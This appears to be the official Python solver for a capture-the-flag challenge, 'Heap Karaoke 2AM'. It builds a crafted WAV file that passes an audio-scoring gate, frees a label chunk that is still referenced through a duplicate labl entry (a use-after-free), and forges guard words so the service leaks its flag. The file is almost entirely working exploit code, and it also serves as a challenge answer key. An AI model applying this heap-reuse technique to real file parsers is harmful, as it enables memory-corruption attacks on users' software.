#!/usr/bin/env python3
"""Official solver for Heap Karaoke 2AM.

The service accepts one WAV per connection. We craft a RIFF file that:

  1. passes the acoustic "midnight score" gate (amplitude / zero-crossing /
     per-window checks, plus two cue points landing exactly on beat
     transitions), which makes the service malloc(256) for the runtime flag;
  2. abuses the label history: a duplicate ``labl`` for the same cue frees the
     first 256-byte lyric while ``label_log[0].text`` keeps pointing at it, so
     the flag's malloc(256) reclaims that freed chunk;
  3. carries a keyed ``enco`` chunk whose three guard words are derived from the
     scored audio and the label state, so ``show_encore`` prints
     ``label_log[0].text`` -- now aliasing the flag buffer.

Run it against a running service:

    python solve.py [HOST] [PORT]      # defaults 127.0.0.1 22014

or just build the payload:

    python solve.py --write exploit.wav
"""

from __future__ import annotations

import argparse
import re
import socket
import struct
import sys

SECRET_SLOT_SIZE = 256
FIRST_LABEL_LEN = SECRET_SLOT_SIZE - 1  # malloc(255 + 1) => the 0x110 tcache bin
CUE_ID = 7
ANCHOR_ID = 0x2A
FLAG_RE = re.compile(rb"CYBLTZ2026\{[^}]+\}")


# --- 32-bit helpers, mirroring the C ---------------------------------------
def u32(x: int) -> int:
    return x & 0xFFFFFFFF


def rotl32(x: int, n: int) -> int:
    x = u32(x)
    return u32((x << n) | (x >> (32 - n)))


# --- RIFF construction ------------------------------------------------------
def chunk(name: bytes, data: bytes) -> bytes:
    out = name + struct.pack("<I", len(data)) + data
    if len(data) & 1:
        out += b"\x00"  # RIFF pad byte for odd-sized chunks
    return out


def wav(chunks: list[bytes]) -> bytes:
    body = b"".join(chunks)
    return b"RIFF" + struct.pack("<I", len(body) + 4) + b"WAVE" + body


def fmt_chunk() -> bytes:
    # PCM, mono, 8000 Hz, 8-bit -- the only format the parser accepts.
    return chunk(b"fmt ", struct.pack("<HHIIHH", 1, 1, 8000, 8000, 1, 8))


def cue_chunk(entries: list[tuple[int, int]]) -> bytes:
    body = struct.pack("<I", len(entries))
    for cue_id, pos in entries:
        body += struct.pack("<II4sIII", cue_id, pos, b"data", 0, 0, pos)
    return chunk(b"cue ", body)


def labl(cue_id: int, text: bytes) -> bytes:
    if not text.startswith(b"LYR:") or b" " not in text:
        raise ValueError("label text must satisfy the service's lyric grammar")
    return chunk(b"labl", struct.pack("<I", cue_id) + text + b"\x00")


def list_adtl(entries: list[tuple[int, bytes]]) -> bytes:
    body = b"adtl" + b"".join(labl(cue_id, text) for cue_id, text in entries)
    return chunk(b"LIST", body)


def good_data() -> bytes:
    # 16 identical 64-sample windows; each window crosses silence (128) four
    # times, so cues at offsets 64 and 512 land on a beat transition.
    block = bytes(
        [128] + [88] * 15 + [128] + [168] * 15 + [128] + [88] * 15 + [128] + [168] * 15
    )
    assert len(block) == 64
    data = bytearray(block * 16)
    data[-1] = 128  # track must end at silence
    return bytes(data)


def bad_data() -> bytes:
    return bytes([128] * 1024)


def data_chunk(good: bool = True) -> bytes:
    return chunk(b"data", good_data() if good else bad_data())


# --- score / guard arithmetic (reversed from the stripped ELF) --------------
def count_zero_crossings(data: bytes) -> int:
    crossings = 0
    prev = data[0] - 128
    for sample in data[1:]:
        cur = sample - 128
        if (prev < 0 and cur >= 0) or (prev >= 0 and cur < 0):
            crossings += 1
        prev = cur
    return crossings


def score_fingerprint(data: bytes, cue_count: int) -> int:
    avg_amp = sum(abs(x - 128) for x in data) // len(data)
    crossings = count_zero_crossings(data)
    h = u32(0x32414D4A ^ len(data))
    for i, sample in enumerate(data):
        h ^= u32(sample + ((i & 0xFF) << 8))
        h = u32(rotl32(h, 5) * 0x45D9F3B + 0x27100001)
    h ^= u32(avg_amp * 0x00010001)
    h ^= u32(crossings * 0x9E3779B1)
    h ^= u32(cue_count * 0x51ED270B)
    return u32(h)


def label_hash(cue_id: int, label: bytes) -> int:
    h = u32(0x6C61626C ^ cue_id)
    for b in label:
        h ^= b
        h = u32(rotl32(h, 7) + 0x165667B1)
    return h


def history_key(labels: list[tuple[int, bytes]]) -> int:
    h = 0x48495354
    for idx, (cue_id, text) in enumerate(labels, start=1):
        h ^= u32(cue_id ^ (len(text) << 16) ^ idx)
        for i, b in enumerate(text):
            h ^= u32(b + ((i & 0xFF) << 8))
            h = u32(rotl32(h, 9) * 0x7FEB352D + 0x846CA68B)
    return u32(h)


def encore_mask(score_key: int) -> int:
    return u32(rotl32(score_key, 3) ^ 0x414D324B)


def encore_guard(
    score_key: int, cue_id: int, label_count: int, active_label: bytes
) -> int:
    h = u32(score_key ^ cue_id ^ u32(label_count * 0x1F123BB5))
    h ^= label_hash(cue_id, active_label)
    return u32(rotl32(h, 11) + 0x2A6D6F6F)


def history_guard(score_key: int, labels: list[tuple[int, bytes]]) -> int:
    return u32(rotl32(history_key(labels) ^ score_key ^ 0x5345544C, 5) + 0x2F6B6F21)


def encore_chunk(
    cue_id: int,
    score_key: int,
    label_count: int,
    active_label: bytes,
    labels: list[tuple[int, bytes]],
) -> bytes:
    encoded_id = u32(cue_id ^ encore_mask(score_key))
    guard = encore_guard(score_key, cue_id, label_count, active_label)
    setlist = history_guard(score_key, labels)
    return chunk(b"enco", struct.pack("<III", encoded_id, guard, setlist))


def lyric_of_len(length: int) -> bytes:
    if length < 8:
        raise ValueError("length too small")
    return b"LYR:" + b"A" * (length - 5) + b" "


def build_payload() -> bytes:
    data = good_data()
    score_key = score_fingerprint(data, cue_count=2)
    first = lyric_of_len(FIRST_LABEL_LEN)  # 255 bytes -> malloc(256), the victim chunk
    active = b"LYR:second chorus survives"  # replacement: different size class
    anchor = b"LYR:anchor beat marker"  # second labelled cue the score gate needs
    labels = [(CUE_ID, first), (ANCHOR_ID, anchor), (CUE_ID, active)]
    return wav(
        [
            fmt_chunk(),
            cue_chunk([(CUE_ID, 64), (ANCHOR_ID, 512)]),
            list_adtl(labels),
            chunk(b"data", data),
            encore_chunk(
                CUE_ID,
                score_key,
                label_count=len(labels),
                active_label=active,
                labels=labels,
            ),
        ]
    )


def solve(host: str, port: int) -> str:
    payload = build_payload()
    with socket.create_connection((host, port), timeout=8) as sock:
        sock.sendall(str(len(payload)).encode() + b"\n" + payload)
        sock.shutdown(socket.SHUT_WR)
        data = b""
        while True:
            part = sock.recv(4096)
            if not part:
                break
            data += part
    match = FLAG_RE.search(data)
    if not match:
        raise RuntimeError(data.decode(errors="replace"))
    return match.group(0).decode()


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", nargs="?", default="127.0.0.1")
    parser.add_argument("port", nargs="?", type=int, default=22014)
    parser.add_argument(
        "--write", metavar="PATH", help="write the payload WAV and exit"
    )
    args = parser.parse_args()

    if args.write:
        with open(args.write, "wb") as f:
            f.write(build_payload())
        print(f"wrote {args.write}", file=sys.stderr)
        return 0

    print(solve(args.host, args.port))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
